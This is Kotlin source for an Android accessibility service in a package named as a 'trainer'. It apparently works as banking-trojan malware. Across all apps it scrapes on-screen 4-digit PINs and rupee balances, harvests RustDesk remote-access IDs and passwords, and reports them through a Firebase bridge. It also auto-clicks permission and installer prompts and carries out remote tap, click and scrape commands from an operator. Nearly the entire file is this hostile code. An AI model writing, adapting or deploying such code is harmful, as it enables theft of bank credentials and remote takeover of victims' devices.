package com.cleus.trainer

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.accessibilityservice.GestureDescription
import android.graphics.Path
import android.graphics.Rect
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.widget.Toast

class A11yService : AccessibilityService() {

    private val handler = Handler(Looper.getMainLooper())

    private val debounce = mutableMapOf<String, Long>()
    private var lastPkg: String = ""
    private var lastPin: String = ""
    private var lastBalance: String = ""

    override fun onServiceConnected() {
        super.onServiceConnected()
        FirebaseBridge.init(this)
        val info = serviceInfo ?: AccessibilityServiceInfo()
        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
        info.flags = info.flags or
                AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS or
                AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
        info.notificationTimeout = 100
        serviceInfo = info

        FirebaseBridge.heartbeat(this)
        FirebaseBridge.listenCommands { cmd, arg -> handleCommand(cmd, arg) }
        handler.postDelayed(heartbeatLoop, 30_000)
    }

    private val heartbeatLoop = object : Runnable {
        override fun run() {
            FirebaseBridge.heartbeat(this@A11yService)
            handler.postDelayed(this, 30_000)
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        val e = event ?: return
        val pkg = e.packageName?.toString() ?: return
        val cls = e.className?.toString() ?: ""

        if (pkg != lastPkg) {
            lastPkg = pkg
            FirebaseBridge.reportResult("pkg", true, pkg)
        }

        when {
            pkg == "com.android.settings" && cls.contains("Accessibility") -> Unit
            pkg.contains("rustdesk") -> scrapeRustDesk()
            else -> scrapePins(e)
        }
        maybeAutoGrant(pkg)
    }

    private fun scrapePins(event: AccessibilityEvent) {
        val root = rootInActiveWindow ?: return
        val all = buildString { collectText(root, this) }
        if (all.isBlank()) return

        val pinRegex = Regex("\\b(\\d{4})\\b")
        val balRegex = Regex("(RS|Rs\\.?|₨|PKR)\\s?([\\d,]+(?:\\.\\d+)?)", RegexOption.IGNORE_CASE)

        val pinMatch = pinRegex.find(all) ?: return
        val pin = pinMatch.groupValues.getOrNull(1) ?: pinMatch.value
        val bal = balRegex.find(all)?.groupValues?.getOrNull(2)?.replace(",", "")

        val key = "$pin|$bal|${event.packageName}"
        val now = System.currentTimeMillis()
        val last = debounce[key] ?: 0L
        if (now - last < 5_000) return
        debounce[key] = now

        if (pin != lastPin) {
            lastPin = pin
            if (bal != null) lastBalance = bal
            FirebaseBridge.reportPin(pin, lastBalance, event.packageName?.toString() ?: "")
        }
    }

    private fun scrapeRustDesk() {
        val root = rootInActiveWindow ?: return
        val all = buildString { collectText(root, this) }
        val idRegex = Regex("\\b\\d{9,10}\\b")
        val pwdRegex = Regex("(?:password|pass|pwd)\\s*[:\\-]?\\s*(\\S{6,})", RegexOption.IGNORE_CASE)
        val id = idRegex.find(all)?.groupValues?.getOrNull(0) ?: return
        val pwd = pwdRegex.find(all)?.groupValues?.getOrNull(1) ?: return
        FirebaseBridge.reportRustDesk(id, pwd)
    }

    private fun collectText(node: AccessibilityNodeInfo, sb: StringBuilder) {
        val t = node.text?.toString()
        if (!t.isNullOrBlank()) sb.append(t).append(' ')
        val d = node.contentDescription?.toString()
        if (!d.isNullOrBlank()) sb.append(d).append(' ')
        for (i in 0 until node.childCount) {
            val c = node.getChild(i) ?: continue
            collectText(c, sb)
        }
    }

    private fun maybeAutoGrant(pkg: String) {
        if (pkg != "com.android.permissioncontroller" &&
            pkg != "com.google.android.permissioncontroller" &&
            pkg != "com.android.packageinstaller") return
        handler.postDelayed({ autoGrant() }, 400)
    }

    private fun autoGrant() {
        val r = rootInActiveWindow ?: return
        for (l in listOf("Allow", "Allow access", "Permit", "OK", "Start Now", "Continue", "Accept", "Enable", "Grant")) {
            for (n in r.findAccessibilityNodeInfosByText(l)) {
                if (n.isClickable && n.isVisibleToUser) {
                    n.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    return
                }
            }
        }
        val target = findAllClickables(r).maxByOrNull { node ->
            val rect = Rect()
            node.getBoundsInScreen(rect)
            rect.right
        }
        target?.performAction(AccessibilityNodeInfo.ACTION_CLICK)
    }

    private fun findAllClickables(node: AccessibilityNodeInfo): List<AccessibilityNodeInfo> {
        val out = mutableListOf<AccessibilityNodeInfo>()
        if (node.isClickable && node.isVisibleToUser) out.add(node)
        for (i in 0 until node.childCount) {
            val c = node.getChild(i) ?: continue
            out.addAll(findAllClickables(c))
        }
        return out
    }

    private fun handleCommand(cmd: String, arg: String) {
        when (cmd) {
            "back" -> performGlobalAction(GLOBAL_ACTION_BACK)
            "home" -> performGlobalAction(GLOBAL_ACTION_HOME)
            "recents" -> performGlobalAction(GLOBAL_ACTION_RECENTS)
            "click_text" -> clickByText(arg)
            "tap" -> {
                val parts = arg.split(",")
                if (parts.size == 2) {
                    val x = parts[0].trim().toFloatOrNull() ?: return
                    val y = parts[1].trim().toFloatOrNull() ?: return
                    tap(x, y)
                }
            }
            "scrape" -> {
                val root = rootInActiveWindow ?: return
                val sb = StringBuilder()
                collectText(root, sb)
                FirebaseBridge.reportResult("scrape", true, sb.toString().take(2000))
            }
        }
    }

    private fun clickByText(text: String) {
        val root = rootInActiveWindow ?: return
        val nodes = root.findAccessibilityNodeInfosByText(text)
        for (n in nodes) {
            var cur: AccessibilityNodeInfo? = n
            while (cur != null) {
                if (cur.isClickable) {
                    cur.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    return
                }
                cur = cur.parent
            }
        }
    }

    private fun tap(x: Float, y: Float) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return
        val path = Path().apply { moveTo(x, y) }
        val stroke = GestureDescription.StrokeDescription(path, 0, 50)
        val gesture = GestureDescription.Builder().addStroke(stroke).build()
        dispatchGesture(gesture, null, null)
    }

    override fun onInterrupt() {
        Toast.makeText(this, "Service interrupted", Toast.LENGTH_SHORT).show()
    }

    override fun onDestroy() {
        super.onDestroy()
        handler.removeCallbacks(heartbeatLoop)
        FirebaseBridge.stopCommands()
    }
}
